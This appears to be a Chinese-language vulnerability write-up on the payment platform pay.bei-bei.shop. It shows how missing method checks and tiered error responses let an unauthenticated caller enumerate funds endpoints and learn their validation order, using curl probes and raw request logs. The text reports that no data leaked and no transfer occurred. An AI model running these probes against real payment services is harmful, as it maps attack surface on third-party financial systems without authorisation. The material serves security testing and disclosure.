# pay.bei-bei.shop /api/* 资金接口族：方法检查缺失 + 错误码分层端点存在性 oracle

## 0. 一句话结论
五个资金侧端点（`/api/pay/create`、`/api/merchant/info`、`/api/merchant/orders`、`/api/transfer/submit`、`/api/pay/notify`）在**零 Cookie / 零 Authorization** 下，无论 `GET`、`OPTIONS` 还是空 body `POST` 都返回 **HTTP 200 + JSON**，既不回 405 也不带 `Allow` 头；错误响应按**固定五级体积/文案**分层，可匿名单发判定「控制器是否存在 / action 是否存在 / 参数是否到达 / 签名是否到达」，并证明**参数校验先于验签**。业务层由 RSA `SHA256withRSA` 验签封住，未泄露任何商户号、余额、结算账户、订单或回调密钥；`transfer/submit` 未产生任何转账。

## 1. 前置条件
- 公网可达的 PHP 聚合支付平台（本实例 Cloudflare 前置、源站 nginx + PHP，`server: cloudflare` / `cf-ray: ...-FRA`）。
- 零账号、零 Cookie、零 Authorization、零 CSRF。
- 必须 `curl -sk --noproxy '*'` 直连；串行间隔 **≥2s**；总请求 ≤40 发，只做点值抽样。
- 全程使用假参数（`pid=1001`、伪造 `sign`、`example.invalid` 回调域），不得带真实商户凭据。

## 2. 主判据 A：方法检查缺失（三发定论）
```bash
H='https://<pay-host>'
# ① POST-only 业务端点用 GET 打
curl -sk --noproxy '*' -i "$H/api/pay/create" | head -8
# ② CORS 预检与业务共用同一 dispatcher
curl -sk --noproxy '*' -i -X OPTIONS "$H/api/transfer/submit" | head -8
# ③ 空 body POST
curl -sk --noproxy '*' -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'Content-Length: 0' \
  "$H/api/merchant/info"
```
实测回显：
```http
HTTP/2 200
content-type: application/json; charset=UTF-8
content-length: 41
{"code":-4,"msg":"未传入任何参数"}
```
判据：**不是 405、没有 `Allow:` 头、也不是 401/403** → 方法约束与鉴权都不在 dispatcher 前置，请求直接落到参数层。

## 3. 主判据 B：五级错误码分层（oracle 核心）
| 观测（全部 HTTP 200） | 体积 | 含义 |
|---|---|---|
| `{"code":-5,"msg":"URL Error!"}` | **30B** | 控制器不存在（如 `/api/__nonexist__`、`/api/`、`/api/order`） |
| `{"code":-5,"msg":"接口方法不存在"}` | **41B** | 控制器存在、action 不存在（如 `/api/pay/nonexist`；`/api/pay/notify` 的 GET/OPTIONS/空 POST 也落这一档） |
| `{"code":-4,"msg":"未传入任何参数"}` | **41B** | action 存在、参数层为空（`/api/pay/create`、`/api/merchant/info`、`/api/merchant/orders`、`/api/transfer/submit`） |
| `{"code":-3,"msg":"缺少签名参数"}` | **38B** | 参数已通过、缺 `sign` |
| `{"code":-3,"msg":"签名校验失败，商户公钥错误"}` | **59B** | `sign` 已存在但验签失败，业务未执行 |

注意 `-5` 与 `-4` 都是 41B，**不能只按长度判**，要连 `msg` 一起看。

## 4. 主判据 C：参数校验先于验签
```bash
# 缺 sign：参数层已过
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'pid=1001&timestamp=1794437807&sign_type=RSA' \
  "$H/api/merchant/info"
# → 200 / 38B / {"code":-3,"msg":"缺少签名参数"}

# 假 sign：进入验签层并被拒
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'pid=1001&timestamp=1794437807&sign_type=RSA&sign=QUFBQQ==' \
  "$H/api/merchant/info"
# → 200 / 59B / {"code":-3,"msg":"签名校验失败，商户公钥错误"}

# 去掉 pid 保留假 sign：退回参数层，说明 pid 是必填门
# → 200 / 41B / {"code":-4,"msg":"未传入任何参数"}
```
推论：服务端顺序为「参数非空 → 必填字段 → sign 存在 → 验签 → 业务」。因此零凭据即可判定「某 action 存在、需要哪些参数名、验签形态」，无需任何密钥。

## 5. 阴性对照（排除通配兜底）
```bash
curl -sk --noproxy '*' "$H/api/__nonexist__"   # 30B URL Error!
curl -sk --noproxy '*' "$H/api/pay/nonexist"   # 41B 接口方法不存在
```
两档与真实 action 的 `-4` 明确可分 → 不是「所有路径都回同一句」的假分叉。

## 6. 判据速查
| 观测 | 结论 |
|---|---|
| POST-only 端点 GET/OPTIONS → 200 + JSON，无 405/Allow | 方法检查缺失，鉴权不前置 |
| 30B「URL Error!」 | 控制器不存在 |
| 41B「接口方法不存在」 | 控制器存在、action 不存在 |
| 41B「未传入任何参数」 | action 存在、参数为空 |
| 38B「缺少签名参数」 | 参数校验通过，验签前置 |
| 59B「签名校验失败，商户公钥错误」 | 业务被验签封住，未执行 |
| 任意 sign 都进入 59B | 无法零凭据伪造，止步于 oracle |

## 7. 常见失败原因
1. **走平台 mitm / HTTP 代理**：TLS EOF 或响应体被改写 → 全阴性假结论。必须 `--noproxy '*'`（python 用 `trust_env=False`）。
2. **请求过密**触发 CF 频控/空回：先降到 ≥2s 重测，勿把限流当分叉结论。
3. **把 41B `-4` 当成「端点不存在」**：`-4` 恰恰证明 action 存在。
4. **与同站 `/api.php` 混判**：`/api.php?act=query&pid=&key=` 是另一套表单网关，判据是 52B `商户ID不存在` / 56B `商户密钥错误`（见 kb 条目 `pay-bei-bei-shop-api-php-merchant-pid-existence-oracle-befor`），不要套用到 `/api/*` JSON 族。
5. **把 HTTP 200 当业务可访问**：业务层被 `SHA256withRSA` 验签挡住，200 只代表进到了校验层。
6. **`/api/pay/notify` 的 action 映射不同**：空请求落在「接口方法不存在」而非「未传入任何参数」，别误判为端点缺失。

## 8. 影响与边界
- 影响：匿名枚举资金侧端点是否存在、探测 action 名、判定参数校验与验签的先后顺序，为后续授权内的接口面测试提供精确打击面；五端点全量暴露说明该 API 族未做统一网关级鉴权。
- 边界（报告必须写清）：**未泄露任何商户号、余额、结算账户、订单、回调密钥**；`/api/transfer/submit` **未产生任何转账**；未突破 `SHA256withRSA`。
- 严重度 **low**（结构层 oracle，无数据读取）。

## 9. 原始请求留档（零 Cookie / 零 Authorization，curl -sk --noproxy '*'）
```http
GET /api/pay/create HTTP/2
Host: <pay-host>
User-Agent: Mozilla/5.0 ...

HTTP/2 200
content-type: application/json; charset=UTF-8
content-length: 41
{"code":-4,"msg":"未传入任何参数"}
```
```http
OPTIONS /api/transfer/submit HTTP/2
Host: <pay-host>

HTTP/2 200
content-length: 41
{"code":-4,"msg":"未传入任何参数"}
```
```http
POST /api/merchant/info HTTP/2
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

HTTP/2 200
content-length: 41
{"code":-4,"msg":"未传入任何参数"}
```
```http
POST /api/merchant/info HTTP/2
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=1001&timestamp=1794437807&sign_type=RSA

HTTP/2 200
content-length: 38
{"code":-3,"msg":"缺少签名参数"}
```
```http
POST /api/merchant/info HTTP/2
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=1001&timestamp=1794437807&sign_type=RSA&sign=QUFBQQ==

HTTP/2 200
content-length: 59
{"code":-3,"msg":"签名校验失败，商户公钥错误"}
```
```http
GET /api/__nonexist__ HTTP/2
Host: <pay-host>

HTTP/2 200
content-length: 30
{"code":-5,"msg":"URL Error!"}
```